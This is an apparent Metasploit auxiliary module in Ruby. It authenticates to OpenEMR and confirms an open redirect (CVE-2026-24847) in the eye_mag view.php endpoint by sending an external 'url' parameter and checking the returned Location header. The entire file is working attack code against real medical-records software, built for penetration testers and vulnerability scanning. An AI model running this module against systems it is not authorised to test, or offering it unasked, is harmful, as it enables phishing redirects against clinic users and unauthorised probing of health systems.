class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0 Eye Module view.php Open Redirect',
        'Description'    => %q{
          This module exploits an open redirect vulnerability in OpenEMR versions
          prior to 8.0.0. The interface/forms/eye_mag/view.php endpoint redirects
          to a caller-supplied 'url' request parameter without any validation
          (header('Location: '.$_REQUEST['url'])). This allows an authenticated
          attacker to redirect users to arbitrary external URLs.

          Patch b924459 (8.0.0) removes the vulnerable code block. This module
          confirms the vulnerability by checking if a request with an external
          URL returns an HTTP 302 redirect with the Location header pointing to
          the attacker-controlled URL.
        },
        'Author'         => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-24847']
        ],
        'DisclosureDate' => 'Feb 20, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'The password for authentication', '']),
        OptString.new('SITE', [true, 'The OpenEMR site identifier', 'default']),
        OptString.new('REDIRECT_URL', [true, 'The external URL to redirect to (for confirmation)', 'http://amender-redirect-marker.invalid/oob'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    check_open_redirect(cookies)
  end

  def do_login
    print_status("Seeding PHP session via login_screen.php...")

    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error("No response from login_screen.php")
      return nil
    end

    cookies = res.get_cookies
    if cookies.empty?
      print_error("No session cookie received from login_screen.php")
      return nil
    end

    print_status("Authenticating as #{datastore['USERNAME']}...")

    res = send_request_cgi(
      'method'    => 'POST',
      'uri'       => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie'    => cookies,
      'vars_get'  => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error("No response from login request")
      return nil
    end

    location = res.headers['Location'] || ''

    if location.include?('login_screen.php') || location.include?('error=1')
      print_error("Authentication failed - invalid credentials or login error")
      return nil
    end

    if res.code == 302 || res.code == 303
      if location.include?('token_main') || location.include?('main.php')
        print_good("Successfully authenticated as #{datastore['USERNAME']}")
      else
        print_warning("Received redirect but location unclear: #{location[0, 60]}")
      end
    elsif res.code == 200 || res.code == 301
      if res.body && (res.body.include?('login_screen.php') || res.body.include?('error'))
        print_error("Authentication failed - login form returned")
        return nil
      end
      print_status("Login response code: #{res.code}")
    else
      print_error("Unexpected response code: #{res.code}")
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.empty?

    cookies
  end

  def check_open_redirect(cookies)
    redirect_url = datastore['REDIRECT_URL']
    print_status("Testing open redirect with URL: #{redirect_url}")

    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'forms', 'eye_mag', 'view.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'url'  => redirect_url,
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error("No response from view.php")
      return
    end

    if res.body && res.body.include?('Site ID is missing')
      print_error("Site ID is missing from session - authentication may have expired")
      return
    end

    if res.body && res.body.include?('login_screen.php')
      print_error("Session expired - redirected to login")
      return
    end

    location = res.headers['Location'] || ''

    print_status("view.php responded with HTTP #{res.code}, Location: #{location[0, 80]}")

    if [301, 302, 303, 307, 308].include?(res.code) && location.include?(redirect_url)
      print_good("VULNERABLE: Open redirect confirmed!")
      print_good("Location header redirects to attacker-controlled URL: #{location}")

      report_vuln(
        host:  rhost,
        port:  rport,
        proto: 'tcp',
        name:  self.name,
        refs:  self.references,
        info:  "Open redirect vulnerability in eye_mag/view.php - redirects to: #{redirect_url}"
      )
    else
      print_error("Not vulnerable - no external redirect detected")
      print_status("Response code: #{res.code}")
      print_status("Location header: #{location.empty? ? '(empty)' : location}")
    end
  end
end
